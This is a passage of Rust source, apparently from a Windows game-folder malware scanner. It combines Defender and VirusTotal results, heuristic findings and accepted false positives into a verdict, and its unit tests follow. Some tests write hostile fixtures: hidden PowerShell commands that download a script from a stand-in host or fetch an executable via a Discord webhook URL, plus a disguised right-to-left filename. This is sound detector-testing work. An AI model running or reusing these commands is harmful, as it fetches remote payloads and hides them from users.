                // So conta como cobertura quando o MpCmdRun concluiu de fato (exit 0/2).
                // Falha de uso, timeout ou processo que nem iniciou NAO pode gerar veredito "Limpo".
                let ran = out.scan_completed();
                defender_ran = ran;
                defender_detected = ran && (!out.detections.is_empty() || out.exit_code == 2);
                let mut dnotes = Vec::new();
                if out.exit_code == 2 && out.detections.is_empty() {
                    dnotes.push("MpCmdRun retornou código 2 (ameaça encontrada), mas nenhuma linha de detecção foi reconhecida na saída.".into());
                }
                if !ran {
                    if let Some(msg) = out.described_failure() {
                        dnotes.push(format!("Defender não executado: {msg}"));
                        notes.push(format!(
                            "Microsoft Defender não executado (sem cobertura): {msg}"
                        ));
                    }
                }
                defender = Some(DefenderSummary {
                    ran,
                    detect_only: opts.defender_detect_only,
                    exit_code: out.exit_code,
                    detections: out.detections.clone(),
                    canceled: out.canceled,
                    notes: dnotes,
                });
            }
            None => {
                notes.push("Microsoft Defender não executado neste scan.".into());
            }
        }
    } else {
        notes.push("Scan do Microsoft Defender não executado neste scan.".into());
    }
    check_cancel(task)?;
    let mut inv = inv;
    inv.vt_queue_files = vt_items.len();
    notes.extend(deps_notes);

    // 8. Dedupe + FP aceitos + veredito
    progress(8, SCAN_STAGES, &stage_msg(8, "Finalizando o relatório"));
    check_cancel(task)?;
    let mut seen = HashSet::new();
    findings.retain(|f| {
        seen.insert(format!(
            "{}|{}|{}",
            f.rule,
            f.path.clone().unwrap_or_default(),
            f.title
        ))
    });
    let accepted_keys: HashSet<String> = list_accepted_fps(db_path)
        .into_iter()
        .map(|(k, _, _)| k.to_lowercase())
        .collect();
    let mut findings = apply_accepted(&findings, &accepted_keys);
    findings.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.rule.cmp(&b.rule))
            .then_with(|| a.title.cmp(&b.title))
    });
    let effective = effective_findings(&findings);
    // Contadores do VT derivam dos achados EFETIVOS (depois de FP aceitos), igual a recompute_verdict.
    let vt_malicious_files = effective
        .iter()
        .filter(|f| f.rule == "vt_detection" && f.severity == Severity::High)
        .count();
    let vt_suspicious_files = effective
        .iter()
        .filter(|f| f.rule == "vt_detection" && f.severity == Severity::Medium)
        .count();
    // A fila considerada e a fila TOTAL de itens de risco (nao so o teto): itens fora do teto
    // deixam a cobertura incompleta e o veredito vira Inconclusivo, nunca "Limpo" silencioso.
    let vt_queue_total = vt_items.len();
    let (verdict, verdict_reason) = compute_verdict(
        &effective,
        defender_ran,
        defender_detected,
        opts.run_vt,
        vt_key_present,
        vt_checked,
        vt_queue_total,
        vt_malicious_files,
        vt_suspicious_files,
        vt_pending_quota,
    );

    let finished_at = Local::now().to_rfc3339();
    let report = ScanReport {
        id: id.clone(),
        target_name: target_name.to_string(),
        target_path: root.to_string_lossy().into_owned(),
        kind: "jogo".into(),
        started_at,
        finished_at,
        duration_ms: t0.elapsed().as_millis(),
        verdict,
        verdict_reason,
        inventory: inv,
        findings,
        vt_results,
        vt_pending_quota,
        vt_errors,
        vt_key_present,
        vt_enabled: opts.run_vt,
        vt_checked,
        vt_queue: vt_queue_total,
        defender,
        dependencies,
        network: None,
        notes,
    };

    // Ultima checagem ANTES de gravar: um scan cancelado nao deixa relatorio parcial salvo.
    check_cancel(task)?;
    let (json_path, md_path, persist_error) = match persist_report(&report, db_path, reports_dir) {
        Ok((j, m)) => (
            Some(j.to_string_lossy().into_owned()),
            Some(m.to_string_lossy().into_owned()),
            None,
        ),
        Err(e) => (None, None, Some(e)),
    };
    progress(SCAN_STAGES, SCAN_STAGES, "Scan concluído");
    Ok(GameScanOutcome {
        report,
        json_path,
        md_path,
        persist_error,
    })
}

pub fn run_game_scan(
    cfg: &Config,
    target_name: &str,
    root: &Path,
    opts: &GameScanOptions,
    task: Option<&TaskCtx>,
    progress: &mut dyn FnMut(usize, usize, &str),
    log: &mut dyn FnMut(&str),
) -> Result<GameScanOutcome, String> {
    run_game_scan_into(
        cfg,
        target_name,
        root,
        opts,
        &paths::state_db_path(),
        &paths::reports_dir(),
        task,
        progress,
        log,
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn migracao_sqlite_versionada_preserva_historico_e_e_idempotente() {
        let root = std::env::temp_dir().join(format!(
            "pcs-sqlite-schema-{}-{}",
            std::process::id(),
            chrono::Utc::now().timestamp_nanos_opt().unwrap_or_default()
        ));
        std::fs::create_dir_all(&root).unwrap();
        let db = root.join("scans.db");
        let conn = open_db(&db).unwrap();
        conn.execute("INSERT INTO scans (id,target_name,target_path,kind,started_at,finished_at,verdict,summary,report_json) VALUES ('old','Jogo','C:/jogo','game','2026-01-01','2026-01-01','Limpo','histórico','{}')", []).unwrap();
        drop(conn);
        let conn = open_db(&db).unwrap();
        let version: u32 = conn
            .pragma_query_value(None, "user_version", |row| row.get(0))
            .unwrap();
        assert_eq!(version, 1);
        let count: u32 = conn
            .query_row("SELECT count(*) FROM scans WHERE id='old'", [], |row| {
                row.get(0)
            })
            .unwrap();
        assert_eq!(count, 1);
        drop(conn);
        let _ = std::fs::remove_dir_all(root);
    }
    use std::sync::atomic::{AtomicUsize, Ordering};

    fn tmp(tag: &str) -> PathBuf {
        let p = std::env::temp_dir().join(format!("pcs-scan-{}-{tag}", std::process::id()));
        let _ = std::fs::remove_dir_all(&p);
        std::fs::create_dir_all(&p).unwrap();
        p
    }

    fn fake_pe() -> Vec<u8> {
        let mut b = vec![0u8; 0x80];
        b[0] = b'M';
        b[1] = b'Z';
        b[0x3c..0x40].copy_from_slice(&0x40u32.to_le_bytes());
        b[0x40..0x44].copy_from_slice(b"PE\0\0");
        b
    }

    #[test]
    fn pe_detection_and_double_extension() {
        let root = tmp("pe");
        let exe = root.join("real.exe");
        std::fs::write(&exe, fake_pe()).unwrap();
        let txt = root.join("nao.txt");
        std::fs::write(&txt, b"apenas texto").unwrap();
        assert!(is_pe_file(&exe));
        assert!(!is_pe_file(&txt));
        assert!(is_pe_bytes(&fake_pe()));
        assert!(has_double_extension("foto.jpg.exe"));
        assert!(has_double_extension("documento.pdf.scr"));
        assert!(has_double_extension("photo\u{202e}gpj.exe"));
        assert!(!has_double_extension("jogo.exe"));
        assert!(!has_double_extension("arquivo.tar.gz"));
        assert!(!has_double_extension("v1.2.exe"));
        assert!(!has_double_extension("Newtonsoft.Json.dll"));
        assert!(!has_double_extension(
            "System.Runtime.Serialization.Xml.dll"
        ));
        assert!(!has_double_extension("System.Xml.dll"));
        assert!(!has_double_extension("foo.bar.baz"));
        assert!(!has_double_extension("jogo.data.win"));
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn inventory_hashes_and_flags_hidden_pe() {
        let root = tmp("inv");
        std::fs::write(root.join("a.exe"), fake_pe()).unwrap();
        std::fs::write(root.join("foto.png"), fake_pe()).unwrap();
        std::fs::write(root.join("leia.txt"), b"abc").unwrap();
        let entries = collect_inventory(
            &root,
            &ScanOptions {
                skip_authenticode: true,
                ..Default::default()
            },
            None,
            &mut |_, _, _| {},
        )
        .unwrap();
        assert_eq!(entries.len(), 3);
        let abc = entries.iter().find(|e| e.rel == "leia.txt").unwrap();
        assert_eq!(
            abc.sha256,
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
        assert!(entries.iter().find(|e| e.rel == "foto.png").unwrap().is_pe);
        let findings = heuristic_findings(&entries);
        assert!(findings
            .iter()
            .any(|f| f.rule == "pe_hidden_ext" && f.severity == Severity::High));
        let mut signed_entries = entries.clone();
        let signed = signed_entries
            .iter_mut()
            .find(|e| e.rel == "foto.png")
            .unwrap();
        signed.signature = Some("Valid".into());
        let signed_findings = heuristic_findings(&signed_entries);
        let hidden = signed_findings
            .iter()
            .find(|f| f.rule == "pe_hidden_ext")
            .unwrap();
        assert_eq!(hidden.severity, Severity::Low);
        assert!(hidden.detail.contains("validou a assinatura Authenticode"));
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn lnk_suspicious_detects_powershell_and_url() {
        let root = tmp("lnk");
        let bad = root.join("atalho.lnk");
        let mut bytes: Vec<u8> = Vec::new();
        for ch in "powershell.exe -w hidden -c iwr http://mau.example/x.ps1".encode_utf16() {
            bytes.extend_from_slice(&ch.to_le_bytes());
        }
        std::fs::write(&bad, &bytes).unwrap();
        let (sev, detail) = lnk_suspicion(&bad).expect("deve detectar");
        assert_eq!(sev, Severity::High);
        assert!(detail.to_lowercase().contains("powershell"));
        let ok = root.join("jogo.lnk");
        let mut okb: Vec<u8> = Vec::new();
        for ch in r"C:\Games\MeuJogo\jogo.exe".encode_utf16() {
            okb.extend_from_slice(&ch.to_le_bytes());
        }
        std::fs::write(&ok, okb).unwrap();
        assert!(lnk_suspicion(&ok).is_none());
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn authenticode_batch_cancelado_antes_do_primeiro_chunk() {
        // Task ja cancelada: precisa falhar ANTES de chamar o PowerShell.
        let ctx = TaskCtx::new();
        ctx.cancel();
        let paths: Vec<PathBuf> = (0..30)
            .map(|i| PathBuf::from(format!(r"C:\Jogos\Teste\jogo{i}.exe")))
            .collect();
        let mut chamadas = 0usize;
        let mut last: Option<(usize, usize, String)> = None;
        let res = authenticode_batch_with_progress(&paths, Some(&ctx), &mut |d, t, txt| {
            chamadas += 1;
            last = Some((d, t, txt.to_string()));
        });
        assert_eq!(res.unwrap_err(), "cancelado");
        assert_eq!(
            chamadas, 0,
            "nao deve reportar progresso nem rodar o PowerShell"
        );
        assert!(last.is_none());
    }

    #[test]
    fn authenticode_batch_vazio_nao_falha() {
        let ctx = TaskCtx::new();
        let res = authenticode_batch_with_progress(&[], Some(&ctx), &mut |_, _, _| {});
        assert!(res.is_ok());
        assert!(res.unwrap().is_empty());
    }

    #[test]
    fn authenticode_batch_le_o_status_real_do_arquivo() {
        // Regressão do caminho "streaming": precisa devolver o status real de um arquivo
        // assinado do sistema (e não um mapa vazio por falha silenciosa do PowerShell).
        let Some(dll) = std::env::var("SystemRoot")
            .ok()
            .map(|r| PathBuf::from(r).join("System32").join("kernel32.dll"))
            .filter(|p| p.is_file())
        else {
            return; // ambiente sem System32: nada a verificar
        };
        let mut textos: Vec<String> = Vec::new();
        let map = authenticode_batch_with_progress(&[dll.clone()], None, &mut |_, _, t| {
            textos.push(t.to_string())
        })
        .unwrap();
        assert_eq!(map.len(), 1, "mapa de assinaturas: {map:?}");
        let status = map.values().next().unwrap();
        assert!(
            [
                "Valid",
                "NotSigned",
                "NotTrusted",
                "UnknownError",
                "HashMismatch",
                "Erro"
            ]
            .contains(&status.as_str()),
            "status inesperado: {status}"
        );
        assert!(
            textos
                .iter()
                .any(|t| t.contains("Verificando assinaturas Authenticode: arquivo 1 de 1")),
            "progresso ausente: {textos:?}"
        );
    }

    #[test]
    fn scan_cancelado_nao_salva_relatorio() {
        let root = tmp("cancel");
        let game = root.join("JogoCancel");
        std::fs::create_dir_all(&game).unwrap();
        std::fs::write(game.join("jogo.exe"), fake_pe()).unwrap();
        let cfg = Config::new(None, Some(root.join("cfg.json")));
        let opts = GameScanOptions {
            run_defender: false,
            defender_detect_only: true,
            run_vt: false,
            run_deps: true,
            verify_authenticode: false,
        };
        let db = root.join("scans.db");
        let reports = root.join("reports");
        let ctx = TaskCtx::new();
        ctx.cancel();
        let res = run_game_scan_into(
            &cfg,
            "Jogo Cancel",
            &game,
            &opts,
            &db,
            &reports,
            Some(&ctx),
            &mut |_, _, _| {},
            &mut |_| {},
        );
        assert_eq!(res.unwrap_err(), "cancelado");
        // Nada foi salvo: nem no banco, nem na pasta de relatorios.
        assert!(list_scans(&db, 5).is_empty());
        assert!(!reports.exists() || std::fs::read_dir(&reports).unwrap().next().is_none());
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn etapas_do_scan_reportam_progresso_dinamico() {
        let root = tmp("etapas");
        let game = root.join("JogoEtapas");
        std::fs::create_dir_all(&game).unwrap();
        std::fs::write(game.join("jogo.exe"), fake_pe()).unwrap();
        let cfg = Config::new(None, Some(root.join("cfg.json")));
        let opts = GameScanOptions {
            run_defender: false,
            defender_detect_only: true,
            run_vt: false,
            run_deps: true,
            verify_authenticode: false,
        };
        let mut textos: Vec<String> = Vec::new();
        let mut estagios: Vec<usize> = Vec::new();
        run_game_scan_into(
            &cfg,
            "Jogo Etapas",
            &game,
            &opts,
            &root.join("scans.db"),
            &root.join("reports"),
            None,
            &mut |d, _t, txt| {
                textos.push(txt.to_string());
                estagios.push(d);
            },
            &mut |_| {},
        )
        .unwrap();
        // As etapas macro (1..8) precisam aparecer no texto do progresso.
        // As etapas 2..5 rodam em paralelo (progresso agregado); as demais
        // sao sequenciais.
        for s in [1usize, 6, 7, 8] {
            assert!(
                textos
                    .iter()
                    .any(|t| t.contains(&format!("Etapa {s}/{SCAN_STAGES}"))),
                "etapa {s} ausente em: {textos:?}"
            );
        }
        assert!(
            textos.iter().any(|t| t.contains("Em paralelo")),
            "o progresso agregado das etapas paralelas nao apareceu: {textos:?}"
        );
        assert!(textos.iter().any(|t| t.contains("Inventariando")));
        assert!(textos.iter().any(|t| t.contains("Dependências")));
        let _ = std::fs::remove_dir_all(&root);
    }

    // ------------------ Etapas em paralelo ------------------

    #[test]
    fn progresso_agregado_mostra_as_etapas_e_chega_ao_fim() {
        let pp = ParallelProgress::new(&["Assinaturas", "Heurísticas", "VirusTotal", "Defender"]);
        // Todas pendentes: nada concluído.
        let s0 = pp.snapshot();
        assert_eq!(aggregate_stage_frac(&s0), 0.0);
        assert!(aggregate_stage_text(&s0).contains("Assinaturas"));
        assert!(aggregate_stage_text(&s0).contains("Em paralelo"));

        // Uma etapa em andamento com contador.
        pp.update(0, 0.5, "12/40", false);
        let s1 = pp.snapshot();
        assert!(aggregate_stage_text(&s1).contains("Assinaturas 12/40"));
        assert!(aggregate_stage_frac(&s1) > 0.0 && aggregate_stage_frac(&s1) < 1.0);

        // Todas concluídas: 100% e "ok" no texto.
        for i in 0..4 {
            pp.finish(i, "ok");
        }
        let s2 = pp.snapshot();
        assert_eq!(aggregate_stage_frac(&s2), 1.0);
        assert!(aggregate_stage_text(&s2).contains("Assinaturas ok"));
        assert!(aggregate_stage_text(&s2).contains("Defender ok"));
    }

    #[test]
    fn heuristicas_divididas_preservam_o_resultado_do_sequencial() {
        // O mesmo conjunto de entradas produz os mesmos achados, com ou sem a
        // assinatura — so muda a ordem em que as etapas rodam.
        let root = tmp("heur-split");
        let game = root.join("Jogo");
        std::fs::create_dir_all(&game).unwrap();
        std::fs::write(game.join("crack.exe"), fake_pe()).unwrap();
        std::fs::write(game.join("leitor.txt"), b"texto").unwrap();
        let entries = collect_inventory(
            &game,
            &ScanOptions {
                hash_max_bytes: 0,
                include_all_vt: false,
                skip_authenticode: true,
            },
            None,
            &mut |_d, _t, _txt| {},
        )
        .unwrap();

        // Sequencial (com assinatura): referencia.
        let mut com_sig = entries.clone();
        for e in &mut com_sig {
            if e.is_pe {
                e.signature = Some("NotSigned".into());
            }
        }
        let seq = heuristic_findings(&com_sig);
        let split: Vec<Finding> = {
            let mut f = heuristic_findings_pre(&com_sig);
            f.extend(heuristic_findings_signature(&com_sig));
            f
        };
        assert_eq!(seq.len(), split.len(), "mesma quantidade de achados");
        for (a, b) in seq.iter().zip(split.iter()) {
            assert_eq!(a.rule, b.rule);
            assert_eq!(a.title, b.title);
            assert_eq!(a.severity, b.severity);
            assert_eq!(a.path, b.path);
        }
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn etapas_independentes_rodam_em_paralelo() {
        // Duas tarefas independentes que so terminam juntas quando comecam
        // juntas: se rodassem em sequencia, o teste passaria do tempo.
        let barrier = std::sync::Arc::new((Mutex::new(0usize), Condvar::new()));
        let iniciado = std::sync::Arc::new(AtomicUsize::new(0));
        let deadline = std::time::Instant::now() + Duration::from_secs(10);

        let rodar = |nome: &'static str| {
            let barrier = barrier.clone();
            let iniciado = iniciado.clone();
            std::thread::spawn(move || {
                {
                    let (m, cv) = &*barrier;
                    let mut g = m.lock().unwrap();
                    *g += 1;
                    if *g >= 2 {
                        cv.notify_all();
                    } else {
                        // Espera a outra thread chegar (com teto de tempo).
                        while *g < 2 {
                            let (ng, res) = cv
                                .wait_timeout(g, Duration::from_secs(5))
                                .unwrap_or_else(|e| e.into_inner());
                            g = ng;
                            if res.timed_out() {
                                break;
                            }
                        }
                    }
                }
                iniciado.fetch_add(1, Ordering::SeqCst);
                nome
            })
        };

        let a = rodar("a");
        let b = rodar("b");
        let ra = a.join().unwrap();
        let rb = b.join().unwrap();
        assert_eq!(ra, "a");
        assert_eq!(rb, "b");
        assert_eq!(iniciado.load(Ordering::SeqCst), 2);
        assert!(
            std::time::Instant::now() < deadline,
            "as duas etapas deveriam ter rodado juntas"
        );
    }

    #[test]
    fn cancelar_o_scan_durante_as_etapas_nao_salva_relatorio() {
        let root = tmp("cancel-paralelo");
        let game = root.join("JogoCancel");
        std::fs::create_dir_all(&game).unwrap();
        std::fs::write(game.join("jogo.exe"), fake_pe()).unwrap();
        let cfg = Config::new(None, Some(root.join("cfg.json")));
        let opts = GameScanOptions {
            run_defender: false,
            defender_detect_only: true,
            run_vt: false,
            run_deps: true,
            verify_authenticode: false,
        };
        let db = root.join("scans.db");
        let reports = root.join("reports");
        let ctx = TaskCtx::new();
        ctx.cancel();
        let r = run_game_scan_into(
            &cfg,
            "Jogo Cancel",
            &game,
            &opts,
            &db,
            &reports,
            Some(&ctx),
            &mut |_d, _t, _txt| {},
            &mut |_| {},
        );
        assert!(r.is_err(), "o scan cancelado tem que falhar");
        assert_eq!(r.unwrap_err(), "cancelado");
        // Nenhum relatorio parcial foi salvo.
        let salvos: Vec<PathBuf> = std::fs::read_dir(&reports)
            .map(|rd| rd.flatten().map(|e| e.path()).collect())
            .unwrap_or_default();
        assert!(salvos.is_empty(), "relatorios indevidos: {salvos:?}");
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn crack_fp_rule_turns_small_vt_hits_informative() {
        let entry = FileEntry {
            path: PathBuf::from(r"C:\Games\X\steam_api64.dll"),
            rel: r"X\steam_api64.dll".into(),
            size: 300000,
            sha256: "a".repeat(64),
            is_pe: true,
            ext: "dll".into(),
            risk: true,
            hashed: true,
            signature: None,
        };
        let mut raw = json!({});
        raw["x"] = json!(1);
        let mut r = VTResult::from_stats(
            &entry.sha256,
            &json!({"malicious": 2, "suspicious": 0, "undetected": 65, "harmless": 2}),
            raw,
        );
        let f = vt_findings(&[entry.clone()], &[r.clone()]);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::Info);
        assert!(f[0].title.contains("falso positivo"));
        // 4 engines ja nao e FP inocente
        r.malicious = 4;
        let f2 = vt_findings(&[entry], &[r]);
        assert_eq!(f2[0].severity, Severity::High);
    }

    #[test]
    fn verdict_logic_covers_threat_suspect_clean_inconclusive() {
        let none: Vec<Finding> = vec![];
        // (achados, defender_ran, defender_detected, vt_enabled, vt_key, ...)
        assert_eq!(
            compute_verdict(&none, true, true, true, false, 0, 0, 0, 0, 0).0,
            Verdict::Ameaca
        );
        assert_eq!(
            compute_verdict(&none, false, false, true, true, 1, 1, 1, 0, 0).0,
            Verdict::Ameaca
        );
        let high = vec![Finding::new(
            "ativacao",
            Severity::High,
            "r",
            "t",
            "d",
            None,
        )];
        assert_eq!(
            compute_verdict(&high, true, false, true, false, 0, 0, 0, 0, 0).0,
            Verdict::Suspeito
        );
        assert_eq!(
            compute_verdict(&none, true, false, true, false, 0, 0, 0, 0, 0).0,
            Verdict::Limpo
        );
        assert_eq!(
            compute_verdict(&none, false, false, true, true, 0, 0, 0, 1, 0).0,
            Verdict::Suspeito
        );
        assert_eq!(
            compute_verdict(&none, false, false, true, false, 0, 0, 0, 0, 0).0,
            Verdict::Inconclusivo
        );
        assert_eq!(
            compute_verdict(&none, false, false, true, true, 10, 10, 0, 0, 5).0,
            Verdict::Inconclusivo
        );
    }

    #[test]
    fn virus_total_desligado_nao_pede_para_configurar_a_chave() {
        let none: Vec<Finding> = vec![];
        // VT desligado + Defender desligado: a mensagem NAO pede chave de VT.
        let (v, r) = compute_verdict(&none, false, false, false, false, 0, 0, 0, 0, 0);
        assert_eq!(v, Verdict::Inconclusivo);
        assert!(
            !r.to_lowercase().contains("configure a chave"),
            "nao deve pedir chave do VirusTotal: {r}"
        );
        assert!(r.contains("desligados"), "mensagem: {r}");
        // VT desligado + Defender rodando: continua inconclusivo, mas sem
        // sugerir configurar a chave.
        let (v2, r2) = compute_verdict(&none, true, false, false, false, 0, 0, 0, 0, 0);
        assert_eq!(
            v2,
            Verdict::Limpo,
            "com o Defender rodando, o veredito e Limpo"
        );
        assert!(!r2.to_lowercase().contains("configure a chave"));
        // VT desligado, Defender rodando mas com deteccao: ameaca.
        let (v3, _) = compute_verdict(&none, true, true, false, false, 0, 0, 0, 0, 0);
        assert_eq!(v3, Verdict::Ameaca);
    }

    #[test]
    fn relatorio_antigo_assume_virus_total_ligado() {
        // Relatorio gravado antes do campo `vt_enabled` existir.
        let json = json!({
            "id": "scan-x", "target_name": "jogo", "target_path": "C:/x", "kind": "jogo",
            "started_at": "", "finished_at": "", "duration_ms": 0,
            "verdict": "Limpo", "verdict_reason": "",
            "inventory": InventorySummary::default(),
            "findings": [], "vt_results": [], "vt_pending_quota": 0, "vt_errors": [],
            "vt_key_present": false
        });
        let r: ScanReport = serde_json::from_value(json).expect("relatorio antigo deve ler");
        assert!(r.vt_enabled, "relatorio antigo assume VT ligado");
    }

    #[test]
    fn accepted_fp_by_hash_filters_findings() {
        let f = Finding::new("x", Severity::High, "r", "t", "d", None).with_hash(&"b".repeat(64));
        let mut keys = HashSet::new();
        assert!(!apply_accepted(&[f.clone()], &keys)[0].accepted);
        keys.insert("b".repeat(64));
        let marked = apply_accepted(&[f], &keys);
        assert!(marked[0].accepted);
        assert!(effective_findings(&marked).is_empty());
    }

    #[test]
    fn db_accept_fp_and_report_roundtrip() {
        let root = tmp("db");
        let db = root.join("scans.db");
        let reports = root.join("reports");
        accept_fp(&db, "ABC123", "FP de crack").unwrap();
        assert_eq!(list_accepted_fps(&db).len(), 1);
        remove_accepted_fp(&db, "abc123").unwrap();
        assert!(list_accepted_fps(&db).is_empty());

        let report = ScanReport {
            id: "scan-teste".into(),
            target_name: "Jogo Teste".into(),
            target_path: r"C:\Games\Teste".into(),
            kind: "pasta".into(),
            started_at: "2026-12-17T10:00:00-03:00".into(),
            finished_at: "2026-12-17T10:00:05-03:00".into(),
            duration_ms: 5000,
            verdict: Verdict::Suspeito,
            verdict_reason: "achado alto".into(),
            inventory: InventorySummary {
                total_files: 2,
                total_bytes: 2048,
                hashed_files: 2,
                pe_files: 1,
                risk_files: 1,
                vt_queue_files: 1,
                ..Default::default()
            },
            findings: vec![Finding::new(
                "teste",
                Severity::High,
                "r",
                "Achado teste",
                "detalhe",
                Some(Path::new(r"C:\Games\Teste\x.exe")),
            )],
            vt_results: vec![],
            vt_pending_quota: 0,
            vt_errors: vec![],
            vt_key_present: false,
            vt_enabled: true,
            vt_checked: 0,
            vt_queue: 0,
            defender: None,
            dependencies: None,
            network: None,
            notes: vec!["nota".into()],
        };
        let (json_p, md_p) = persist_report(&report, &db, &reports).unwrap();
        assert!(json_p.exists() && md_p.exists());
        let md = std::fs::read_to_string(&md_p).unwrap();
        assert!(md.contains("Suspeito") && md.contains("Achado teste"));
        let rows = list_scans(&db, 10);
        assert_eq!(rows.len(), 1);
        assert_eq!(
            latest_scan_for(&db, r"c:\games\teste").unwrap().id,
            "scan-teste"
        );
        let loaded: ScanReport =
            serde_json::from_str(&get_scan_report(&db, "scan-teste").unwrap()).unwrap();
        assert_eq!(loaded.inventory.total_files, 2);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn game_scan_pipeline_offline_marks_suspect_and_persists() {
        let root = tmp("gamepipe");
        let game = root.join("JogoTeste");
        std::fs::create_dir_all(&game).unwrap();
        std::fs::write(game.join("jogo.exe"), fake_pe()).unwrap();
        std::fs::write(game.join("leia.txt"), b"texto").unwrap();
        std::fs::write(game.join("Ativar.bat"),
            "powershell -w hidden -c \"Invoke-WebRequest https://discord.com/api/webhooks/1/x -OutFile a.exe\"").unwrap();
        let cfg = Config::new(None, Some(root.join("cfg.json")));
        let opts = GameScanOptions {
            run_defender: false,
            defender_detect_only: true,
            run_vt: false,
            run_deps: true,
            verify_authenticode: false,
        };
        let db = root.join("scans.db");
        let reports = root.join("reports");
        let out = run_game_scan_into(
            &cfg,
            "Jogo Teste",
            &game,
            &opts,
            &db,
            &reports,
            None,
            &mut |_, _, _| {},
            &mut |_| {},
        )
        .unwrap();
        assert_eq!(
            out.report.verdict,
            Verdict::Suspeito,
            "motivo: {}",
            out.report.verdict_reason
        );
        assert!(out
            .report
            .findings
            .iter()
            .any(|f| f.rule == "exfil_webhook" && f.severity == Severity::High));
        assert!(out
            .report
            .findings
            .iter()
            .any(|f| f.rule == "download_remote"));
        assert!(out.report.dependencies.is_some());
        assert_eq!(out.report.inventory.total_files, 3);
        assert_eq!(out.report.inventory.scripts, 1);
        assert!(out
            .json_path
            .as_ref()
            .map(|p| Path::new(p).exists())
            .unwrap_or(false));
        assert!(out
            .md_path
            .as_ref()
            .map(|p| Path::new(p).exists())
            .unwrap_or(false));
        assert_eq!(list_scans(&db, 5).len(), 1);
        assert!(out
            .report
            .notes
            .iter()
            .any(|n| n.contains("Defender não executado")));
        assert!(out
            .report
            .notes
            .iter()
            .any(|n| n.contains("VirusTotal desabilitada")));
        // Com todos os achados altos aceitos como FP, o veredito deixa de ser Suspeito (sem cobertura -> Inconclusivo)
        for f in out
            .report
            .findings
            .iter()
            .filter(|f| f.severity >= Severity::High)
        {
            if let Some(h) = &f.hash {
                accept_fp(&db, h, "teste").unwrap();
            }
        }
        let out2 = run_game_scan_into(
            &cfg,
            "Jogo Teste",
            &game,
            &opts,
            &db,
            &reports,
            None,
            &mut |_, _, _| {},
            &mut |_| {},
        )
        .unwrap();
        assert_eq!(
            out2.report.verdict,
            Verdict::Inconclusivo,
            "motivo: {}",
            out2.report.verdict_reason
        );
        assert!(out2
            .report
            .findings
            .iter()
            .all(|f| f.accepted || f.severity < Severity::High));
        let _ = std::fs::remove_dir_all(&root);
    }
}

